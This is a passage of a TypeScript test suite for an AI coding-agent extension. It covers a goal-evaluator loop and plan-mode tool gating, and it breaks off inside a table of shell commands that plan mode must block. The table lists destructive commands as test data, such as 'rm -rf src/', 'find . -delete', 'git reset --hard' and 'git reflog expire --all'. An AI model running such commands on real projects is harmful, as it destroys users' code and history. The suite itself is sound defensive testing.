    const ctx = fakeCtx({
      mode: "tui",
      sessionManager: {
        getBranch: () => [{ type: "custom", customType: "pi-plan-btw", data: { query: "What file?", answer: "file.ts", timestamp: 1 } }],
        getSessionFile: () => "/test/session.jsonl",
      },
      ui: { editor: async (title: string, content: string) => { editorTitle = title; editorContent = content; } },
    });

    await commands.btw.handler("", ctx);
    assert.ok(editorTitle.startsWith("BTW recall:"));
    assert.equal(editorContent, "file.ts");
  });

  it("recalls via notification in non-TUI modes", async () => {
    const { commands } = createFakePi(["read"]);
    const notifications: Array<{ message: string; type?: string }> = [];
    const ctx = fakeCtx({
      mode: "rpc",
      hasUI: true,
      sessionManager: {
        getBranch: () => [{ type: "custom", customType: "pi-plan-btw", data: { query: "What file?", answer: "file.ts", timestamp: 1 } }],
        getSessionFile: () => "/test/session.jsonl",
      },
      ui: { notify: (message: string, type?: string) => { notifications.push({ message, type }); } },
    });

    await commands.btw.handler("", ctx);
    assert.deepEqual(notifications, [{ message: "file.ts", type: "warning" }]);
  });
});

describe("goal", () => {
  function evaluatorResponse(text: string): any {
    return {
      async *[Symbol.asyncIterator]() { yield { type: "text_delta", delta: text }; },
      result: async () => ({ stopReason: "stop", content: [{ type: "text", text }] }),
    };
  }

  function setupGoal(models: any[] = [{ provider: "test", id: "model-1", contextWindow: 8192 }]) {
    let evaluatorText = '{"met": false, "reason": "still working"}';
    let config = { maxTurns: DEFAULT_GOAL_MAX_TURNS };
    let goal: GoalState | undefined;
    let goalModel: string | undefined;
    let planMode = false;
    let flowActive = false;
    let captured: any;
    const sent: { content: string; options?: any }[] = [];
    const messages: any[] = [];
    const notices: string[] = [];
    const modelSets: (string | undefined)[] = [];
    const commands: Record<string, any> = {};
    const pi: any = {
      registerCommand(name: string, def: any) { commands[name] = def; },
      getActiveTools: () => [], setActiveTools: () => {},
    };
    const accessors: GoalAccessors = {
      getModel: () => goalModel,
      setModel: async (m) => { goalModel = m; modelSets.push(m); },
      getGoal: () => goal,
      commit: (_ctx, next) => { goal = next ?? undefined; },
      isPlanMode: () => planMode,
      isFlowActive: () => flowActive,
      loadConfig: async () => config,
      sendUserMessage: (content, options) => { sent.push({ content, options }); },
      sendMessage: (m) => { messages.push(m); },
    };
    registerGoal(pi, accessors);
    const ctx: any = {
      mode: "print", hasUI: false, cwd: TMP,
      model: { provider: models[0].provider, id: models[0].id },
      modelRegistry: {
        getAvailable: () => models,
        find: (p: string, id: string) => models.find((m) => m.provider === p && m.id === id),
        getApiKeyAndHeaders: async () => ({ ok: true, apiKey: "k", headers: {}, env: {} }),
        getRegisteredProviderConfig: () => ({ streamSimple: (_m: any, context: any) => { captured = context; return evaluatorResponse(evaluatorText); } }),
        refresh: async () => {}, getError: () => undefined,
      },
      sessionManager: {
        getEntries: () => [{ type: "message", id: "1", parentId: null, timestamp: "2026-01-01T00:00:00.000Z", message: { role: "user", content: [{ type: "text", text: "do the work" }], timestamp: 1 } }],
        getLeafId: () => "1",
      },
      ui: { notify: (m: string) => { notices.push(m); }, setStatus: () => {}, custom: async () => undefined },
    };
    return {
      commands, accessors, ctx, sent, messages, notices, modelSets,
      getGoal: () => goal,
      setEvaluator: (t: string) => { evaluatorText = t; },
      setConfig: (maxTurns: number) => { config = { maxTurns }; },
      setPlanMode: (v: boolean) => { planMode = v; },
      setFlowActive: (v: boolean) => { flowActive = v; },
      captured: () => captured,
    };
  }

  it("registers /goal and /goal-model", () => {
    const { commands } = setupGoal();
    assert.ok(commands.goal, "/goal registered");
    assert.ok(commands["goal-model"], "/goal-model registered");
  });

  it("sets an active goal and starts the first turn", async () => {
    const { commands, ctx, sent, getGoal } = setupGoal();
    await commands.goal.handler("All tests pass", ctx);
    const g = getGoal()!;
    assert.equal(g.condition, "All tests pass");
    assert.equal(g.active, true);
    assert.equal(g.turns, 0);
    assert.equal(g.maxTurns, DEFAULT_GOAL_MAX_TURNS);
    assert.deepEqual(sent[0].options, { deliverAs: "followUp" });
    assert.match(sent[0].content, /All tests pass/);
  });

  it("refuses to set in plan mode or during an active flow", async () => {
    const r = setupGoal();
    r.setPlanMode(true);
    await r.commands.goal.handler("x", r.ctx);
    assert.equal(r.getGoal(), undefined);
    assert.equal(r.sent.length, 0);
    assert.match(r.notices[r.notices.length - 1], /Exit plan mode/);
    r.setPlanMode(false);
    r.setFlowActive(true);
    await r.commands.goal.handler("y", r.ctx);
    assert.equal(r.getGoal(), undefined);
    assert.equal(r.sent.length, 0);
    assert.match(r.notices[r.notices.length - 1], /workflow is active/);
  });

  it("evaluator 'met' clears the goal and records an achievement", async () => {
    const r = setupGoal();
    await r.commands.goal.handler("Ship it", r.ctx);
    r.setEvaluator('{"met": true, "reason": "build is green"}');
    await advanceGoal(r.ctx, r.accessors);
    assert.equal(r.getGoal(), undefined, "goal cleared on met");
    assert.equal(r.messages.length, 1);
    assert.equal(r.messages[0].customType, "pi-plan-goal");
    assert.match(r.messages[0].content, /Goal achieved/);
    assert.match(r.notices[r.notices.length - 1], /achieved/);
  });

  it("evaluator 'not met' continues with a followUp and counts the turn", async () => {
    const r = setupGoal();
    await r.commands.goal.handler("Migrate the module", r.ctx);
    r.setEvaluator('{"met": false, "reason": "2 call sites remain"}');
    await advanceGoal(r.ctx, r.accessors);
    const g = r.getGoal()!;
    assert.equal(g.active, true);
    assert.equal(g.turns, 1);
    assert.equal(g.lastReason, "2 call sites remain");
    assert.match(r.sent[r.sent.length - 1].content, /Goal not yet met: 2 call sites remain/);
  });

  it("stops at the maxTurns cap without sending another turn", async () => {
    const r = setupGoal();
    r.setConfig(1);
    await r.commands.goal.handler("Work", r.ctx);
    r.setEvaluator('{"met": false, "reason": "nope"}');
    await advanceGoal(r.ctx, r.accessors);
    const g = r.getGoal()!;
    assert.equal(g.active, false, "goal deactivated at cap");
    assert.equal(g.turns, 1);
    assert.equal(r.sent.length, 1, "only the initial turn was sent");
    assert.match(r.notices[r.notices.length - 1], /stopped after/);
  });

  it("parses the evaluator conservatively when JSON is malformed", async () => {
    const r = setupGoal();
    await r.commands.goal.handler("Make build green", r.ctx);
    r.setEvaluator("the work is basically done maybe");
    await advanceGoal(r.ctx, r.accessors);
    const g = r.getGoal()!;
    assert.equal(g.active, true, "unparseable is treated as not-met, never a false success");
    assert.equal(g.turns, 1);
  });

  it("does not overlap evaluations (re-entrancy guard)", async () => {
    const r = setupGoal();
    await r.commands.goal.handler("Work", r.ctx);
    let release!: () => void;
    const hang = new Promise<void>((done) => { release = done; });
    let evalCalls = 0;
    r.ctx.modelRegistry.getRegisteredProviderConfig = () => ({
      streamSimple: () => ({
        async *[Symbol.asyncIterator]() { evalCalls += 1; await hang; yield { type: "text_delta", delta: '{"met": false, "reason": "x"}' }; },
        result: async () => { await hang; return { stopReason: "stop", content: [{ type: "text", text: '{"met": false, "reason": "x"}' }] }; },
      }),
    });
    const first = advanceGoal(r.ctx, r.accessors);
    await Promise.resolve();
    const sentBefore = r.sent.length;
    await advanceGoal(r.ctx, r.accessors);
    assert.equal(evalCalls, 0, "overlapping call did not start a second evaluation (iterator not entered)");
    assert.equal(r.sent.length, sentBefore, "no followUp while the first evaluation is in flight");
    release();
    await first;
    assert.ok(r.sent.length > sentBefore, "first evaluation sent a followUp after release");
  });

  it("ignores a stale evaluation when the goal is replaced mid-eval (same condition)", async () => {
    const r = setupGoal();
    await r.commands.goal.handler("Same condition", r.ctx);
    const original = r.getGoal()!;
    let release!: () => void;
    const hang = new Promise<void>((done) => { release = done; });
    r.ctx.modelRegistry.getRegisteredProviderConfig = () => ({
      streamSimple: () => ({
        async *[Symbol.asyncIterator]() { await hang; yield { type: "text_delta", delta: '{"met": true, "reason": "done"}' }; },
        result: async () => { await hang; return { stopReason: "stop", content: [{ type: "text", text: '{"met": true, "reason": "done"}' }] }; },
      }),
    });
    const first = advanceGoal(r.ctx, r.accessors);
    await Promise.resolve();
    // Clear + re-set the SAME condition while the evaluation is in flight
    await r.commands.goal.handler("clear", r.ctx);
    await r.commands.goal.handler("Same condition", r.ctx);
    const replacement = r.getGoal()!;
    assert.notEqual(replacement, original, "re-set created a new goal object");
    assert.equal(replacement.turns, 0, "replacement starts fresh");
    release();
    await first;
    const after = r.getGoal()!;
    assert.equal(after, replacement, "stale met-true did not clear the replacement");
    assert.equal(after.turns, 0, "stale result did not increment the replacement's turns");
    assert.equal(after.active, true, "replacement remains active");
  });

  it("pauses the goal when the evaluator fails (no clear, no followUp)", async () => {
    const r = setupGoal();
    await r.commands.goal.handler("Work", r.ctx);
    const sentBefore = r.sent.length;
    // runIsolated throws when stopReason !== "stop" (isolated-model.ts) — exercise that path
    r.ctx.modelRegistry.getRegisteredProviderConfig = () => ({
      streamSimple: () => ({
        async *[Symbol.asyncIterator]() { /* evaluator error: no deltas */ },
        result: async () => ({ stopReason: "length", errorMessage: "context limit hit" }),
      }),
    });
    await advanceGoal(r.ctx, r.accessors);
    const g = r.getGoal()!;
    assert.equal(g.active, true, "goal stays active (paused, not cleared)");
    assert.equal(g.paused, true, "goal paused on evaluator failure");
    assert.equal(r.sent.length, sentBefore, "no followUp sent on failure");
    assert.match(r.notices[r.notices.length - 1], /paused/);
  });

  it("injects the condition and a transcript into the evaluator prompt", async () => {
    const r = setupGoal();
    await r.commands.goal.handler("Make build green", r.ctx);
    await advanceGoal(r.ctx, r.accessors);
    const prompt = r.captured().messages[0].content[0].text;
    assert.match(prompt, /Make build green/);
    assert.match(prompt, /<conversation>/);
    assert.match(r.captured().systemPrompt, /STRICT JSON/);
  });

  it("pause stops the loop and resume restarts it", async () => {
    const r = setupGoal();
    await r.commands.goal.handler("Work", r.ctx);
    await r.commands.goal.handler("pause", r.ctx);
    assert.equal(r.getGoal()!.paused, true);
    const before = r.sent.length;
    r.setEvaluator('{"met": false, "reason": "x"}');
    await advanceGoal(r.ctx, r.accessors);
    assert.equal(r.sent.length, before, "paused goal does not continue");
    await r.commands.goal.handler("resume", r.ctx);
    assert.equal(r.getGoal()!.paused, false);
    assert.match(r.sent[r.sent.length - 1].content, /Resuming goal/);
  });

  it("clears via every alias", async () => {
    const r = setupGoal();
    for (const alias of ["clear", "stop", "off", "reset", "none", "cancel"]) {
      await r.commands.goal.handler("Work " + alias, r.ctx);
      assert.ok(r.getGoal()?.active, `${alias}: goal set`);
      await r.commands.goal.handler(alias, r.ctx);
      assert.equal(r.getGoal(), undefined, `${alias}: goal cleared`);
    }
  });

  it("reports status with condition, turns, and cap", async () => {
    const r = setupGoal();
    await r.commands.goal.handler("", r.ctx);
    assert.match(r.notices[r.notices.length - 1], /No goal set/);
    await r.commands.goal.handler("Ship it", r.ctx);
    await r.commands.goal.handler("", r.ctx);
    assert.match(r.notices[r.notices.length - 1], /Ship it[\s\S]*Turn 0\/50/);
  });

  it("/goal-model selects by ref and bare id, clears with off, rejects headless ambiguity", async () => {
    const models = [
      { provider: "test", id: "goal-eval", contextWindow: 256 },
      { provider: "test", id: "unique", contextWindow: 256 },
      { provider: "openai", id: "shared", contextWindow: 256 },
      { provider: "other", id: "shared", contextWindow: 256 },
    ];
    const r = setupGoal(models);
    await r.commands["goal-model"].handler("test/goal-eval", r.ctx);
    assert.equal(r.modelSets[r.modelSets.length - 1], "test/goal-eval");
    await r.commands["goal-model"].handler("unique", r.ctx);
    assert.equal(r.modelSets[r.modelSets.length - 1], "test/unique", "bare id selects");
    await assert.rejects(() => r.commands["goal-model"].handler("shared", r.ctx), /Usage: \/goal-model/);
    assert.equal(r.modelSets[r.modelSets.length - 1], "test/unique", "ambiguity leaves the model unchanged");
    await r.commands["goal-model"].handler("off", r.ctx);
    assert.equal(r.modelSets[r.modelSets.length - 1], undefined);
  });
});

describe("goal integration", () => {
  it("agent_settled drives the goal loop after /goal is set", async () => {
    const { handlers, commands, sentMessages, customMessages } = createFakePi(["read"]);
    let evaluatorText = '{"met": false, "reason": "not done"}';
    const response: any = {
      async *[Symbol.asyncIterator]() { yield { type: "text_delta", delta: evaluatorText }; },
      result: async () => ({ stopReason: "stop", content: [{ type: "text", text: evaluatorText }] }),
    };
    const ctx = fakeCtx({
      hasUI: true,
      model: { provider: "test", id: "m" },
      isProjectTrusted: () => false,
      modelRegistry: {
        getAvailable: () => [{ provider: "test", id: "m", contextWindow: 8192 }],
        find: (p: string, id: string) => ({ provider: p, id, contextWindow: 8192 }),
        getApiKeyAndHeaders: async () => ({ ok: true, apiKey: "k", headers: {}, env: {} }),
        getRegisteredProviderConfig: () => ({ streamSimple: () => response }),
      },
      sessionManager: {
        getBranch: () => [],
        getEntries: () => [{ type: "message", id: "1", parentId: null, timestamp: "2026-01-01T00:00:00.000Z", message: { role: "user", content: [{ type: "text", text: "go" }], timestamp: 1 } }],
        getLeafId: () => "1",
        getSessionFile: () => "/t/s.jsonl",
      },
      ui: { notify: () => {}, setStatus: () => {}, theme: { fg: (_s: string, t: string) => t } },
    });

    await commands.goal.handler("Finish the migration", ctx);
    assert.equal(sentMessages.length, 1, "first turn sent on set");

    await handlers.agent_settled?.[0]({}, ctx);
    assert.equal(sentMessages.length, 2, "followUp sent when not met");

    evaluatorText = '{"met": true, "reason": "migration complete"}';
    await handlers.agent_settled?.[0]({}, ctx);
    assert.equal(sentMessages.length, 2, "no further turn once met");
    assert.ok(customMessages.some((m: any) => m.message.customType === "pi-plan-goal"), "achievement recorded as a transcript entry");
  });

  it("session_start resets an active goal's turn counter and timer (per-segment cap)", async () => {
    const oldStart = 1_000;
    const { handlers, entries } = createFakePi(["read"]);
    const ctx = fakeCtx({
      hasUI: true,
      isProjectTrusted: () => false,
      sessionManager: {
        getBranch: () => [{ type: "custom", customType: "pi-plan", data: { enabled: false, planThinking: "high", normalThinking: "medium", goal: { condition: "Finish it", active: true, paused: false, startedAt: oldStart, turns: 40, maxTurns: 50 } } }],
      },
      ui: { notify: () => {}, setStatus: () => {}, setWidget: () => {}, theme: { fg: (_s: string, t: string) => t } },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const planEntries = entries.filter((e: any) => e.customType === "pi-plan");
    const last = planEntries[planEntries.length - 1];
    assert.ok(last, "session_start persisted state for the active goal");
    assert.equal(last.data.goal.active, true);
    assert.equal(last.data.goal.turns, 0, "turn counter reset on session_start");
    assert.ok(last.data.goal.startedAt > oldStart, "timer refreshed on session_start");
  });
});

describe("plan-mode tool lists", () => {
  it("includes all known read/research tools", () => {
    for (const tool of ["read", "grep", "find", "ls", "ffgrep", "fffind", "web_search", "web_extract",
      "serena_check_onboarding_performed", "serena_find_symbol", "serena_get_symbols_overview",
      "munin_search", "munin_get", "munin_list",
      "evolve_reflect",
      "windows_shell_detect", "windows_audit_log", "windows_path_to_windows", "windows_path_to_wsl",
      "windows_path_to_gitbash", "windows_path_quote", "windows_safety_classify", "windows_doctor",
      "windows_tool_discover", "windows_wsl_list_distros",
    ]) {
      assert.ok(READ_ONLY_TOOLS.has(tool), `${tool} in known-read set`);
    }
  });

  it("hard-blocks known source mutators", () => {
    for (const tool of ["edit", "write", "apply_patch", "str_replace_editor",
      "serena_replace_symbol_body", "serena_insert_before_symbol",
      "serena_rename_symbol", "serena_replace_content",
      "munin_store", "munin_delete",
      "evolve_save",
    ]) {
      assert.ok(BLOCKED_TOOLS.has(tool), `${tool} should be blocked`);
    }
  });

  it("does not gate ask_user_question as plan-only (now available in any mode)", () => {
    // ask_user_question is mode-agnostic; write_plan is also always available.
    // No PLAN_ONLY_TOOLS set remains after generalizing ask_user_question.
    assert.ok(!READ_ONLY_TOOLS.has("edit"), "sanity: edit is not read-only");
  });
});

describe("plan mode prompt composition", () => {
  it("chains systemPrompt with plan instructions via before_agent_start", async () => {
    const { handlers } = createFakePi(["read", "ffgrep"], { plan: true });

    const ssHandler = handlers.session_start?.[0];
    assert.ok(ssHandler);
    await ssHandler({ reason: "startup" }, fakeCtx({ model: { provider: "test", id: "m" } }));

    const basHandler = handlers.before_agent_start?.[0];
    assert.ok(basHandler);

    const result = await basHandler(
      { systemPrompt: "[Base prompt]\n\n[Ponytail mode active]", systemPromptOptions: {} },
      fakeCtx({ model: { provider: "test", id: "m" } }),
    );

    assert.ok(result);
    assert.ok(result.systemPrompt.includes("[Base prompt]\n\n[Ponytail mode active]"), "base prompt preserved");
    assert.ok(result.systemPrompt.includes("## Plan Mode"), "plan mode header added");
    assert.ok(result.systemPrompt.includes("smallest complete"), "smallest complete change rule");
    assert.ok(result.systemPrompt.includes("read-only planning mode"), "read-only mode stated");
    assert.ok(result.systemPrompt.includes("Read-only bash commands (ls, grep, find, git status) run automatically"), "safe bash auto-run stated");
    assert.ok(result.systemPrompt.includes("every segment is read-only"), "segment-level pipelines stated");
    assert.ok(!result.systemPrompt.includes("Strict single read-only bash commands"));
  });

  it("names the active spec while the write gate is locked", async () => {
    const { handlers } = createFakePi(["read"], {});
    const specPath = path.join(TMP, ".agents", "specs", "spec.md");
    const ctx = fakeCtx({
      sessionManager: { getBranch: () => [{ type: "custom", customType: "pi-plan", data: { enabled: true, specGateActive: true, specGatePlanMode: false, specPath } }] },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const result = await handlers.before_agent_start?.[0]({ systemPrompt: "[Base]", systemPromptOptions: {} }, ctx);
    assert.ok(result?.systemPrompt.includes("An active draft specification is at .agents/specs/spec.md"));
    assert.ok(result?.systemPrompt.includes("workspace writes remain locked until /specs-approve"));
  });

  it("does not inject plan prompt when not in plan mode", async () => {
    const { handlers } = createFakePi(["read"], {});
    const basHandler = handlers.before_agent_start?.[0];
    assert.ok(basHandler);

    const result = await basHandler(
      { systemPrompt: "[Base]", systemPromptOptions: {} },
      fakeCtx(),
    );
    assert.equal(result, undefined);
  });
});

describe("tool gating in plan mode", () => {
  it("auto-allows known read/research tools in baseline", async () => {
    const tools = ["read", "grep", "find", "ls", "ffgrep", "web_search", "serena_check_onboarding_performed", "serena_find_symbol"];
    const { handlers } = createFakePi(tools, { plan: true });
    const ctx = fakeCtx({ hasUI: true });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const tc = handlers.tool_call?.[0];
    assert.ok(tc);

    for (const tool of tools) {
      const r = await tc({ toolName: tool, input: {} }, ctx);
      assert.equal(r, undefined, `${tool} auto-allowed`);
    }
  });

  it("requires confirmation for baseline custom tools not in known-read set", async () => {
    const { handlers } = createFakePi(["obsidian", "custom_research_tool", "read"], { plan: true });
    let confirmed: string[] = [];
    const ctx = fakeCtx({
      hasUI: true,
      ui: {
        confirm: async () => true,
        select: async (title: string) => { confirmed.push(title); return "Allow once"; }, editor: async () => "",
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        theme: { fg: (_s: string, t: string) => t },
      },
    });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const tc = handlers.tool_call?.[0];
    assert.ok(tc);

    // obsidian is baseline but not in READ_ONLY_TOOLS → needs confirm
    const r1 = await tc({ toolName: "obsidian", input: { run: "read" } }, ctx);
    assert.equal(r1, undefined, "obsidian allowed after confirm");
    assert.ok(confirmed.some(c => c.includes("obsidian")), "obsidian confirmed");

    // read is both baseline and in READ_ONLY_TOOLS → auto-allowed
    const r2 = await tc({ toolName: "read", input: { path: "f.ts" } }, ctx);
    assert.equal(r2, undefined, "read auto-allowed");
    assert.equal(confirmed.length, 1, "only obsidian triggered confirm");
  });

  it("'Allow for this session' suppresses subsequent prompts for the same tool", async () => {
    const choices: (string | undefined)[] = ["Allow for this session", "Deny"];
    const prompts: string[] = [];
    const { handlers } = createFakePi(["read", "obsidian", "bash"], { plan: true });
    const ctx = fakeCtx({
      hasUI: true,
      ui: {
        confirm: async () => false,
        select: async (title: string) => { prompts.push(title); return choices.shift() ?? "Deny"; }, editor: async () => "",
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        theme: { fg: (_s: string, t: string) => t },
      },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const tc = handlers.tool_call?.[0];
    assert.ok(tc);

    // First obsidian call: user picks "Allow for this session" → allowed.
    assert.equal(await tc({ toolName: "obsidian", input: {} }, ctx), undefined);
    // Second obsidian call: no prompt (next choice "Deny" would block if prompted).
    assert.equal(await tc({ toolName: "obsidian", input: {} }, ctx), undefined, "session allow suppresses re-prompt");
    assert.equal(prompts.length, 1, "only one prompt for obsidian");

    // Bash session-allow is keyed by first token: same executable re-allowed, different still prompts.
    const bashChoices: (string | undefined)[] = ["Allow for this session", "Deny"];
    ctx.ui.select = async (title: string) => { prompts.push(title); return bashChoices.shift() ?? "Deny"; };
    assert.equal(await tc({ toolName: "bash", input: { command: "npm test" } }, ctx), undefined);
    assert.equal(await tc({ toolName: "bash", input: { command: "npm test -- --grep foo" } }, ctx), undefined, "same executable session-allowed");
    const blocked = await tc({ toolName: "bash", input: { command: "node script.js" } }, ctx);
    assert.ok(blocked?.block, "different executable still prompts");
    assert.equal(prompts.length, 3);
  });

  it("session allows do not survive session_start and interpreters are keyed by full command (review fixes)", async () => {
    const prompts: string[] = [];
    const { handlers } = createFakePi(["read", "bash", "subagent"], { plan: true });
    const ctx = fakeCtx({
      hasUI: true,
      ui: {
        confirm: async () => false,
        select: async (title: string) => { prompts.push(title); return "Allow for this session"; }, editor: async () => "",
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        theme: { fg: (_s: string, t: string) => t },
      },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const tc = handlers.tool_call?.[0];
    assert.ok(tc);

    // Approve `node script.js` for the session.
    assert.equal(await tc({ toolName: "bash", input: { command: "node script.js" } }, ctx), undefined);
    // Same exact command: remembered (no new prompt).
    const promptsBefore = prompts.length;
    assert.equal(await tc({ toolName: "bash", input: { command: "node script.js" } }, ctx), undefined);
    assert.equal(prompts.length, promptsBefore, "exact interpreter command session-allowed");
    // A DIFFERENT node payload must still prompt (interpreter → full-command key).
    const blocked = await tc({ toolName: "bash", input: { command: "node -e 'rm x'" } }, ctx);
    assert.equal(blocked, undefined, "different node payload prompted then allowed");
    assert.equal(prompts.length, promptsBefore + 1, "different node payload re-prompted");

    // Session replacement clears the allows (startup re-arms plan mode from
    // the --plan flag, so only the allows are what changes).
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await tc({ toolName: "bash", input: { command: "node script.js" } }, ctx);
    assert.equal(prompts.length, promptsBefore + 2, "session_start cleared planSessionAllows");
  });

  it("session_tree branch switch clears session approvals (0.16.4)", async () => {
    const prompts: string[] = [];
    const { handlers } = createFakePi(["read", "bash"], { plan: true });
    const ctx = fakeCtx({
      hasUI: true,
      // The switched-to branch persists plan mode — approvals must not carry
      // over even though plan mode itself is restored.
      sessionManager: { getBranch: () => [{ type: "custom", customType: "pi-plan", data: { enabled: true } }] },
      ui: {
        confirm: async () => false,
        select: async (title: string) => { prompts.push(title); return "Allow for this session"; }, editor: async () => "",
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        theme: { fg: (_s: string, t: string) => t },
      },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const tc = handlers.tool_call?.[0];
    assert.ok(tc);

    // Approve `node script.js` for the plan session.
    assert.equal(await tc({ toolName: "bash", input: { command: "node script.js" } }, ctx), undefined);
    assert.equal(await tc({ toolName: "bash", input: { command: "node script.js" } }, ctx), undefined, "session-allowed");
    const promptsBefore = prompts.length;

    // Branch switch must clear the allows — the restored branch's plan session
    // starts with no inherited approvals.
    await handlers.session_tree?.[0]({}, ctx);
    await tc({ toolName: "bash", input: { command: "node script.js" } }, ctx);
    assert.equal(prompts.length, promptsBefore + 1, "branch switch cleared planSessionAllows");
  });

  it("subagent session allows are keyed per requested agent set (review fix)", async () => {
    const prompts: string[] = [];
    const { handlers } = createFakePi(["read", "subagent"], { plan: true });
    const ctx = fakeCtx({
      hasUI: true,
      ui: {
        confirm: async () => false,
        select: async (title: string) => { prompts.push(title); return "Allow for this session"; }, editor: async () => "",
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        theme: { fg: (_s: string, t: string) => t },
      },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const tc = handlers.tool_call?.[0];
    assert.ok(tc);

    // Approve worker once.
    assert.equal(await tc({ toolName: "subagent", input: { agent: "worker", task: "x" } }, ctx), undefined);
    const promptsBefore = prompts.length;
    // Same agent set: remembered.
    assert.equal(await tc({ toolName: "subagent", input: { agent: "worker", task: "y" } }, ctx), undefined);
    assert.equal(prompts.length, promptsBefore, "same agent set session-allowed");
    // A DIFFERENT mutating agent must still prompt.
    await tc({ toolName: "subagent", input: { agent: "general-purpose", task: "z" } }, ctx);
    assert.equal(prompts.length, promptsBefore + 1, "different mutating agent re-prompted");
  });

  it("blocks direct source mutators", async () => {
    const { handlers } = createFakePi(["read", "edit", "write"], { plan: true });
    const ctx = fakeCtx({ hasUI: true });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const tc = handlers.tool_call?.[0];
    assert.ok(tc);

    const r1 = await tc({ toolName: "edit", input: { path: "f.ts" } }, ctx);
    assert.ok(r1?.block, "edit blocked");
    assert.ok(r1?.reason?.includes("write_plan"));

    const r2 = await tc({ toolName: "write", input: { path: "f.ts" } }, ctx);
    assert.ok(r2?.block, "write blocked");
  });

  it("requires confirmation for unknown executables and honors approval or rejection", async () => {
    const decisions = [true, false];
    const confirmations: string[] = [];
    const { handlers } = createFakePi(["read", "bash"], { plan: true });
    const ctx = fakeCtx({
      hasUI: true,
      ui: {
        confirm: async () => true,
        select: async (title: string) => { confirmations.push(title); return decisions.shift()! ? "Allow once" : "Deny"; }, editor: async () => "",
        setStatus: () => {}, setWidget: () => {}, notify: () => {},
        theme: { fg: (_s: string, t: string) => t },
      },
    });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const tc = handlers.tool_call?.[0];
    assert.ok(tc);
    assert.equal(await tc({ toolName: "bash", input: { command: "npm test" } }, ctx), undefined, "approved command allowed");
    const rejected = await tc({ toolName: "bash", input: { command: "npm test" } }, ctx);
    assert.ok(rejected?.block, "declined command blocked");
    assert.equal(confirmations.length, 2);
    assert.ok(confirmations.every((body) => body.includes("may execute repository-controlled code or modify files")));
  });

  it("denies confirmation-required commands when UI is not available", async () => {
    const { handlers } = createFakePi(["read", "bash"], { plan: true });
    const ctx = fakeCtx({ hasUI: false });

    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const tc = handlers.tool_call?.[0];
    assert.ok(tc);
    const r = await tc({ toolName: "bash", input: { command: "npm test" } }, ctx);
    assert.ok(r?.block);
    assert.ok(r?.reason?.includes("requires confirmation"));
  });

  const WRITE_CASES = [
    ["heredoc", "cat > file << 'EOF'\ndata\nEOF"],
    ["redirect", "echo hello > output.txt"],
    ["redirect without spaces", "echo hello>output.txt"],
    ["sed -i", "sed -i 's/foo/bar/g' file.txt"],
    ["sed backup", "sed -i.bak 's/foo/bar/g' file.txt"],
    ["sed long option", "sed --in-place 's/foo/bar/g' file.txt"],
    ["sed write", "sed -n '1w output.txt' input.txt"],
    ["sed glued w write", "sed -n '1wout' input.txt"],
    // perl/ruby in-place edits (the sed -i equivalent) — live-caught mutating a
    // file during plan mode via the confirm tier.
    ["perl -pi -e", "perl -pi -e 's/a - b/a + b/' math.js"],
    ["perl -i -pe", "perl -i -pe 's/a - b/a + b/' math.js"],
    ["perl -pi.bak", "perl -pi.bak -e 's/a - b/a + b/' math.js"],
    ["ruby -i", "ruby -i -pe 'gsub(/a - b/, \"a + b\")' math.js"],
    ["tee", "echo data | tee output.txt"],
    ["find delete", "find . -delete"],
    ["find exec", "find . -exec touch marker +"],
    ["find output", "find . -fprint output.txt"],
    ["sort output", "sort -o output.txt input.txt"],
    ["git mutation", "git reset --hard"],
    ["git output", "git show --output=patch HEAD"],
    ["git clone", "git clone https://example.com/repo.git"],
    ["git fetch", "git fetch origin"],
    ["git pull", "git pull origin main"],
    ["git config add", "git config --add core.foo bar"],
    ["git config set", "git config user.email a@b.com"],
    ["git remote add", "git remote add origin https://example.com/repo.git"],
    ["git tag create", "git tag v1.0.0"],
    ["git reflog expire", "git reflog expire --expire=now --all"],
    ["git checkout", "git checkout -b new-branch"],
    ["git stash push", "git stash push"],
    ["known writer", "cp source target"],
    ["absolute writer", "/bin/rm output.txt"],
    ["wrapped writer", "sudo rm output.txt"],
    ["writer in pipeline", "cat file.txt | tee out.txt"],
    ["writer in chain", "ls -la; cp a b"],
    ["mixed chain with redirect", "grep foo src | head > out.txt"],
    ["fd-dup with extra redirect", "grep foo src 2>&1 > out.txt"],
    ["stderr to file", "grep foo src 2> err.log"],
    ["stdin redirect", "grep foo < input.txt"],
    ["command wrapper runs a writer", "command rm -rf src/"],
    ["command -p wrapper", "command -p bash -c 'touch x'"],
    ["redirect to /dev/null-prefixed file", "grep -n x src/*.ts >/dev/null2 && echo done"],
    ["append stderr to file", "sort data 2>>err.log"],
    ["quoted string with redirect-ish text plus real redirect", "echo 'use 2>&1 here' > real.txt"],
    ["git -C quoted path push", "git -C \"my repo\" push origin main"],
    ["command substitution", "echo $(touch marker)"],
    ["command substitution in pipeline", "grep foo src | echo $(touch marker)"],
    ["awk print redirect", "awk '{print $1 > \"out.txt\"}' file"],
    ["sort combined -no", "sort -no output.txt input.txt"],
    ["sort combined -on", "sort -on output.txt input.txt"],
    // 0.12.0: a raw newline is a separator, not a write — each line still classifies
    ["newline-separated writer", "echo hi\nrm -rf x"],
    ["assignment-prefixed writer", "VAR=x rm -rf x"],
    ["xargs writer payload", "grep -rl foo . | xargs rm -rf"],
    ["writer after flow keyword", "while read -r f; do rm -rf $f; done"],
  ];

  for (const [label, cmd] of WRITE_CASES) {
    it(`blocks write commands in plan mode (${label})`, async () => {
      const { handlers } = createFakePi(["read", "bash"], { plan: true });
      const ctx = fakeCtx({ hasUI: true });
